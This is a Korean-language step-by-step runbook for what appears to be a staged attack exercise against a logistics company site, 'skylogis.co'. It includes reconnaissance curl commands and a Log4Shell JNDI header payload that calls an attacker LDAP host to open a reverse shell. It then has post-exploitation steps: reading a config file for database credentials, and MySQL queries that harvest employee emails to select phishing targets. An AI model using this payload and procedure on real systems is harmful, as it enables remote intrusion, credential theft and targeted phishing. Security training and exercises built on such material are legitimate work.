# 1단계 — 웹 침투(Log4Shell) · 내부 DB 정보 수집

> 실행 위치별로 정리. 스크립트는 준비용만, 공격 행위는 직접 셸에서 수행.

## 사전 준비 (Kali)

```bash
# targets.env 세팅
cp common/targets.env.example common/targets.env
vi common/targets.env   # Kali IP, C2 키 등 채우기

# C2 인프라 기동 (tmux 4개 창: tunnel, ldap, http, listener)
bash stage1-log4shell-db/01-ssh-tunnel-and-servers.sh
```

기동 후 `tmux attach -t stage1`으로 4개 창 모두 대기 중인지 확인.

---

## STEP 1 — 정찰 (Kali 터미널)

> 공격자가 왜 이 사이트를 타겟으로 잡았는지, 어떻게 취약점을 추정했는지.

```bash
# A1-00a: 포털 응답 헤더 확인
curl -skI https://skylogis.co
```

**확인할 것:** `Server`, `X-Powered-By` 헤더에서 Java/Spring 힌트.

```bash
# A1-00b: API 엔드포인트 탐색
curl -sk https://skylogis.co/api/shipments?trackingNo=SL-202612-000001 | head -20
```

**확인할 것:** JSON 응답 구조, Spring Boot 에러 형식 등.

```bash
# A1-00c: 기술 스택 추정 → Log4j 가능성 판단
# Spring Boot + Java → Log4j 사용 가능성 높음
# X-Api-Version 같은 커스텀 헤더 존재 → 로깅 대상 추정
```

---

## STEP 2 — JNDI 주입 (Kali 터미널)

```bash
# A1-01: 정상 요청 (기준선 — 응답 코드·시간 기록)
curl -sk -o /dev/null -w "HTTP %{http_code}  %{time_total}s\n" \
  "https://skylogis.co/api/shipments?trackingNo=SL-202612-000001"
```

```bash
# A1-02: JNDI 페이로드 전송 (X-Api-Version 헤더)
curl -sk -o /dev/null -w "HTTP %{http_code}  %{time_total}s\n" \
  -H 'X-Api-Version: ${jndi:ldap://10.30.10.20:1389/ReverseShell}' \
  "https://skylogis.co/api/shipments?trackingNo=SL-202612-000001"
```

**확인:** `tmux:listener` 창에서 셸 연결 확인. `skylogis` 사용자 셸이 뜨면 성공.

---

## STEP 3 — 셸 정찰 (웹 EC2 리버스셸)

> tmux:listener에 연결된 셸에서 하나씩 입력.

```bash
# A1-04: 기본 정찰
id
hostname
ip a
ps aux | head -20
ss -tlnp
```

```bash
# A1-05: DB 자격증명 탈취
cat /etc/skylogis/application.properties
```

**확인할 것:** `spring.datasource.username=webapp_user`, `spring.datasource.password=...` 값.

---

## STEP 4 — DB 열거 (웹 EC2 리버스셸)

```bash
# A1-06: DB 접속 (위에서 얻은 자격증명 사용)
mysql -h 10.20.30.20 -u webapp_user -p skylogis_db
```

비밀번호 입력 후 SQL 프롬프트에서:

```sql
-- A1-06: 테이블 목록
SHOW TABLES;

-- A1-07: 직원 정보 수집 (피싱 대상 선정 근거)
SELECT employee_no, employee_name, department, work_email
  FROM employees
 ORDER BY department, employee_no;

-- A1-08: 접근 한계 확인 (ERROR 1142 기대)
SELECT * FROM shipment_recipients LIMIT 1;
SELECT * FROM partner_accounts LIMIT 1;

-- A1-09: 추가 정보
SELECT partner_id, company_name, business_no FROM partners LIMIT 10;
SELECT shipment_id, tracking_no, status FROM shipments LIMIT 10;
```

**확인할 것:**
- `employees` 20명 조회 성공 → 2단계 피싱 대상 선정
- `shipment_recipients`, `partner_accounts` → `ERROR 1142` → 추가 침투 동기
- `application.properties`에서 API 서버(`10.20.30.30:5000`) 주소 노출 확인

---

## 완료 체크리스트

- [ ] 셸 획득 (`skylogis` uid 1500)
- [ ] `webapp_user` 자격증명 확보
- [ ] `employees` 20명 이메일·부서 확보
- [ ] `shipment_recipients` 접근 거부 확인
- [ ] tmux:listener 셸 유지 (2단계·4단계에서 재사용)
- [ ] 시각 기록 (각 행위 ID별 UTC 타임스탬프)
